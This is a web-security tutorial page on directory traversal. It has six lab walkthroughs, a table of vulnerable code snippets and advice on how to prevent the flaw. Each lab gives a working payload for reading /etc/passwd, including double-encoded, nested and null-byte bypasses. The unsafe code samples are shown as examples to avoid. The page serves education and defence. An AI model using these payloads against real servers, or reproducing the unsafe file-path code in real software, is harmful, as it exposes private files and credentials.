[Home](../README.md) / [All topics](README.md) / Files and server

# Directory traversal

> **In plain words:** A changed file path makes the server hand over files it should keep private.

"Please bring me photo 218." No problem. "Please go up three floors, into the private office, and bring me the password list." If the server says "no problem" again, you've found directory traversal.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [How it works](#how-it-works) · [Types](#types) · [Labs](#labs) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (6)</b></summary>

1. [Simple case](#lab-simple-case)
2. [Traversal blocked, absolute path accepted](#lab-traversal-blocked-absolute-path-accepted)
3. [Traversal removed once](#lab-traversal-removed-once)
4. [Traversal removed before a second decode](#lab-traversal-removed-before-a-second-decode)
5. [Start of the path is checked](#lab-start-of-the-path-is-checked)
6. [File ending is checked](#lab-file-ending-is-checked)

</details>

## So, what is it?

Directory traversal, also called path traversal, uses sequences such as `../` to leave the intended folder. It can expose:

- Application code and data
- Passwords for back-end systems
- Sensitive operating system files

## Impact: why should you care?

It's only a file, right? It depends which one:

- Passwords, keys and source code are read.
- The attacker learns enough to plan the next step.
- If files can also be written, the attacker may take over the server.

## How it works

1. A page loads an image by name: `/loadImage?filename=218.png`
2. The server reads `/var/www/images/218.png`.
3. The attacker asks for `/loadImage?filename=../../../etc/passwd`.
4. The server reads `/var/www/images/../../../etc/passwd`, which is `/etc/passwd`.

On Windows, both `../` and `..\` work:

```text
https://insecure-website.com/loadImage?filename=..\..\..\windows\win.ini
```

## Types

| Type | Example request | Unsafe code |
|---|---|---|
| Relative path | `GET /download?file=../../../../etc/passwd` | `readfile("uploads/" . $_GET['file']);` |
| Absolute path | `GET /view?file=/etc/passwd` | `readfile($_GET['file']);` |
| Full control of the file name | `POST /export` with `filename=../../config.php` | `new File(request.getParameter("filename"));` |

## Labs

Same treasure six times, but a different lock each time. Try to guess the bypass before you read it.

In all six labs, the goal is to read `/etc/passwd`. Start the same way: open a product, find the image request in Burp and send it to Repeater. Then change `filename`.

### Lab: Simple case

**Your goal:** Read `/etc/passwd`.

**The method:** Go up three folders, then down to the file.

**Let's do it, step by step**

1. Set the file name and send it:

```text
../../../etc/passwd
```

### Lab: Traversal blocked, absolute path accepted

**Your goal:** Read `/etc/passwd`.

**The method:** `../` is blocked, so give the full address of the file.

**Let's do it, step by step**

1. Try `../../../etc/passwd`. It fails.
2. Send:

```text
/etc/passwd
```

### Lab: Traversal removed once

**Your goal:** Read `/etc/passwd`.

**The method:** The filter removes `../` one time. What remains of `....//` is `../`.

**Let's do it, step by step**

1. Send:

```text
....//....//....//etc/passwd
```

### Lab: Traversal removed before a second decode

**Your goal:** Read `/etc/passwd`.

**The method:** The filter checks first and decodes afterwards. Encode twice, so it sees nothing suspicious.

**Let's do it, step by step**

1. Try `%2e%2e%2f`. It fails.
2. Encode the percent sign too and send:

```text
..%252f..%252f..%252fetc/passwd
```

### Lab: Start of the path is checked

**Your goal:** Read `/etc/passwd`.

**The method:** Begin with the folder the site expects, then walk out of it.

**Let's do it, step by step**

1. See that the normal value starts with `/var/www/images/`.
2. Send:

```text
/var/www/images/../../../etc/passwd
```

### Lab: File ending is checked

**Your goal:** Read `/etc/passwd`.

**The method:** `%00` is a null byte. In older software it ends the text early, so `.png` satisfies the check but is ignored.

**Let's do it, step by step**

1. Send:

```text
../../../etc/passwd%00.png
```

## Mitigation: how do we fix it?

So how do you keep visitors on their own floor?

- Do not build file paths from user input.
- If you must, compare the input with a list of allowed names and check that the final path stays in the intended folder.
- Restrict file permissions.
- Add a web application firewall (WAF) as an extra layer.

---

### Before you go

Six locks, six ways past them. Next, what if the server doesn't only read the file, but runs it?

Previous: [WebSocket vulnerabilities](27-websockets.md) | Next: [File inclusion (LFI and RFI)](29-file-inclusion.md)
